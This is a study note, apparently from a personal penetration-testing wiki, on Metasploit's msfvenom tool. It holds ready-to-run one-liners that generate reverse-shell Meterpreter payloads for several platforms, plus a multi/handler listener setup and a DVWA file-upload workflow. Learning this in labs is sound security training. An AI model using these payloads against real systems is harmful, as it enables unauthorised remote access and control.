---
tags: [metasploit]
---
# msfvenom

Back to [[Metasploit]]

Standalone tool to **generate payloads as files** in many formats (exe, elf, php, asp, py, dll…) for many OSes. Replaced the old `msfpayload` + `msfencode`.

Use it when there's **no ready exploit** — e.g. a file-upload vuln where you plant your own shell.

## Anatomy of the command
```
msfvenom -p <payload> LHOST=<you> LPORT=<port> -f <format> > out.file
```
| Flag | Meaning |
|---|---|
| `-p` | Payload |
| `LHOST` / `LPORT` | **Your** IP and listener port (payload calls back here) |
| `-f` | Output format (`-f exe`, `raw`, `elf`…) |
| `-e` | Encoder (e.g. `-e php/base64`) |
| `-l payloads` / `-l formats` | List payloads / formats |

## Ready-made one-liners
```bash
# Linux
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
# then on target: chmod +x shell.elf && ./shell.elf

# Windows
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe > shell.exe

# PHP
msfvenom -p php/meterpreter_reverse_tcp LHOST=IP LPORT=PORT -f raw > shell.php

# ASP
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f asp > shell.asp

# Python
msfvenom -p cmd/unix/reverse_python LHOST=IP LPORT=PORT -f raw > shell.py
```
📝 `.elf` = Linux's `.exe`. Raw PHP output is missing `<?php` / `?>` tags — **add them** before use.

## ⚠️ Encoders ≠ AV bypass
Encoders just **encode** the payload. They may dodge some signature AV, but real evasion needs proper obfuscation / shellcode injection. (Same point as [[Modules]].)

## Handlers — catching the shell
A msfvenom payload is just a file; **you** must catch the callback. (Exploit modules do this automatically; standalone payloads don't.) Catching a callback = **"catching a shell"**.

Use **multi/handler** — works for any payload, shell or Meterpreter:
```
use exploit/multi/handler
set payload <same payload as msfvenom>
set LHOST <same>
set LPORT <same>
run        # waits for the connection
```
🔑 **The handler's payload/LHOST/LPORT must exactly match the msfvenom payload.**

## 🧩 Full workflow (e.g. DVWA file upload)
1. `msfvenom` → generate the shell file
2. `use exploit/multi/handler` → start the listener
3. Upload / execute the shell on the target → connection caught
